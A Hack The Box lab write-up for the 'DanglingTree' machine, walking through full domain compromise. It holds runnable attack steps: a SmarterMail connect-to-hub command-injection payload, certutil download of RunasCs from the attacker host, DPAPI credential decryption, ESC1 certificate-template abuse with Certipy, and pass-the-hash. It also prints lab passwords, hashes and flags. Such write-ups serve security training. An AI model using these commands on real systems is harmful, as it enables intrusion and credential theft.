# HTB DanglingTree write-up

Target: 10.129.189.180
Domain: danglingtree.htb
Host: dc.danglingtree.htb

## 1. Recon and initial credentials

The host exposed Active Directory services, IIS, RDP, and Windows Admin Center (WAC) on port 6600. Anonymous SMB access revealed an IT share containing a PDF with a starter account.

nmap -Pn -n --top-ports 1000 --open -T4 10.129.189.180
smbclient.py -no-pass -inputfile /tmp/smbcmds 'guest@10.129.189.180'

The share contained Security/DanglingTree_RoE_Assessment.pdf. Its contents provided:

anderson.w : R3dT3am@Acc3ss#01

WAC accepted these credentials. Its login requires fetching a CSRF token, requesting an RSA key, encrypting the login packet with RSA-OAEP/SHA-256, then posting it to /api/user/login. The resulting session can invoke PowerShell through:

POST /api/nodes/dc/features/powershellApi/invokeCommand
{"properties":{"command":"whoami"}}

That returned danglingtree\anderson.w. WAC’s root page returned HTTP 403 but still included the CSRF token and supported the login flow.

## 2. Pivot to svc_mail

The mail service was listening locally on port 17017. SmarterMail’s unauthenticated connect-to-hub endpoint could be made to fetch an attacker-controlled JSON configuration. Its SystemMount.CommandMount field ran as svc_mail.

I hosted a small HTTP server on my HTB VPN address, 10.10.17.145:8082, returning this payload for POST requests:

{
  "ClusterID": "random-guid",
  "SharedSecret": "pwnd",
  "TargetHubs": {"a": "b"},
  "IsStandby": false,
  "SystemMount": {
    "Enabled": true,
    "ReadOnly": false,
    "MountPath": "C:\\smpwn_unique-value",
    "CommandMount": "cmd /c whoami > C:\\ProgramData\\svc_out.txt",
    "UseArgumentsInCommand": false
  },
  "SystemAdminUsernames": ["svc_mail"]
}

The mount path needs to be new each time, so the command runs on repeated requests. From WAC, I triggered it against the local SmarterMail API:

$b = @{
  hubAddress = "http://10.10.17.145:8082"
  oneTimePassword = "x"
  nodeName = "dc"
} | ConvertTo-Json -Compress

try {
  Invoke-RestMethod `
    -Uri "http://127.0.0.1:17017/api/v1/settings/sysadmin/connect-to-hub" `
    -Method POST -Body $b -ContentType "application/json" -TimeoutSec 60 |
    Out-Null
} catch {}

Start-Sleep 3
[IO.File]::ReadAllText("C:\ProgramData\svc_out.txt")

The output was danglingtree\svc_mail. This connect-to-hub path is also described in the DanglingTree walkthrough (https://tempets.hashnode.dev/htb-danglingtree-season-11).

## 3. Get the user flag as noah.b

SmarterMail’s retained domain backup contained Noah’s encrypted mailbox password. I used:

noah.b : RiverDragon#Storm25

To run a command in Noah’s context, I downloaded RunasCs to the DC and used it from a subsequent CommandMount:

certutil -urlcache -split -f http://10.10.17.145:8083/RunasCs.exe C:\ProgramData\RunasCs.exe
C:\ProgramData\RunasCs.exe noah.b RiverDragon#Storm25 "cmd /c type C:\Users\noah.b\Desktop\user.txt > C:\ProgramData\uflag.txt"

I read C:\ProgramData\uflag.txt back through WAC.

User flag: edd7de5006097c72eadaaaa778bd1bcc

## 4. Decrypt Noah’s saved Alex credential

As Noah, cmdkey /list showed a saved domain credential for alex.o. The relevant DPAPI files on this instance were:

C:\Users\noah.b\AppData\Roaming\Microsoft\Protect\S-1-5-21-4220238332-57023728-1129110646-1602\f53fcaba-f057-48e8-8f92-0180d274bf0f
C:\Users\noah.b\AppData\Roaming\Microsoft\Credentials\57FFB67D684C67F09E7153B9C7CC3940

I base64-encoded those files on the target, transferred the text back through WAC, and decoded them locally. The SID came from whoami /user as Noah.

dpapi.py masterkey \
  -file master.bin \
  -sid S-1-5-21-4220238332-57023728-1129110646-1602 \
  -password 'RiverDragon#Storm25'

dpapi.py credential \
  -file cred.bin \
  -key 0x7120d9adb3b8ccd8901bf9e2a29afabcbbcbdb5a13a24a1817bda49097c7ff3c8e5d71f34ae43850a136dc64dbd37061d4f9c34bdbdca21aa8af57d26baad0d8

The saved credential decrypted to:

alex.o : SunsetMountainPeak@2025

## 5. Reset Jake’s password

Alex was a member of support-it, which had permission to reset jake.h’s password. I used BloodyAD:

bloodyAD -d danglingtree.htb \
  -u alex.o -p 'SunsetMountainPeak@2025' \
  -H 10.129.189.180 \
  set password jake.h 'TempNewPass#47'

Jake was also in Template_Editors and Helpdesk_Cert_Support, which mattered for the CA path.

## 6. Recreate the dangling certificate template

The CA published EmployeeAuthTemplate, but that template object was absent from Active Directory. Jake could create certificate template objects, so I recreated it over LDAPS with pKICertificateTemplate attributes. The key properties were:

{
    "objectClass": ["top", "pKICertificateTemplate"],
    "cn": "EmployeeAuthTemplate",
    "displayName": "EmployeeAuthTemplate",
    "flags": 131680,
    "revision": 100,
    "pKIDefaultKeySpec": 1,
    "pKIKeyUsage": b"\xa0\x00",
    "pKICriticalExtensions": ["2.5.29.15"],
    "pKIExtendedKeyUsage": ["1.3.6.1.5.5.7.3.2"],
    "pKIDefaultCSPs": ["1,Microsoft RSA SChannel Cryptographic Provider"],
    "pKIExpirationPeriod": struct.pack("<q", -315360000000000),
    "pKIOverlapPeriod": struct.pack("<q", -36288000000000),
    "msPKI-Certificate-Name-Flag": 1,
    "msPKI-Enrollment-Flag": 0,
    "msPKI-Minimal-Key-Size": 2048,
    "msPKI-Private-Key-Flag": 0,
    "msPKI-RA-Signature": 0,
    "msPKI-Template-Minor-Revision": 1,
    "msPKI-Template-Schema-Version": 2,
    "msPKI-Certificate-Application-Policy": ["1.3.6.1.5.5.7.3.2"],
    "msPKI-Cert-Template-OID":
        "1.3.6.1.4.1.311.21.8.9999999.8888888.7777777.6666666.5555555.1.33.1"
}

The template’s name flag allowed the requester to supply a subject, and its application policy allowed client authentication. As the template owner, Jake could grant himself full control:

bloodyAD -d danglingtree.htb \
  -u jake.h -p 'TempNewPass#47' \
  -H 10.129.189.180 \
  add genericAll \
  'CN=EmployeeAuthTemplate,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb' \
  jake.h

Certipy then identified it as ESC1. The missing-template recreation technique and template attributes are also shown in this template creation script (https://github.com/hieuit0903/htbacademy/blob/main/MediumLab/DanglingTree/Create_tempalteobject.py).

## 7. Request an Administrator certificate and get root

The normal RPC request timed out, but Certipy’s DCOM enrollment path worked. I requested a certificate with Administrator’s UPN and SID:

certipy req \
  -u 'jake.h@danglingtree.htb' -p 'TempNewPass#47' \
  -dc-ip 10.129.189.180 \
  -target dc.danglingtree.htb -target-ip 10.129.189.180 \
  -ca danglingtree-DC-CA \
  -template EmployeeAuthTemplate \
  -upn administrator@danglingtree.htb \
  -sid S-1-5-21-4220238332-57023728-1129110646-500 \
  -out admin.pfx -dcom

The DC clock was seven hours ahead of the attack host. Nmap reported the DC’s time, and I ran Certipy with a matching local clock:

faketime '2026-10-30 18:26:00' certipy auth \
  -pfx admin.pfx \
  -dc-ip 10.129.189.180 \
  -username Administrator \
  -domain danglingtree.htb

Certipy retrieved the Administrator hash:

aad3b435b51404eeaad3b435b51404ee:8cacb3a97e460c65d105ca7cd9913925

Finally, I used pass-the-hash to read the root flag:

psexec.py \
  -hashes aad3b435b51404eeaad3b435b51404ee:8cacb3a97e460c65d105ca7cd9913925 \
  -target-ip 10.129.189.180 \
  'DANGLINGTREE/Administrator@10.129.189.180' \
  'cmd.exe /c type C:\Users\Administrator\Desktop\root.txt'

Root flag: bc3c1a10141dd220c6495d5120047d09
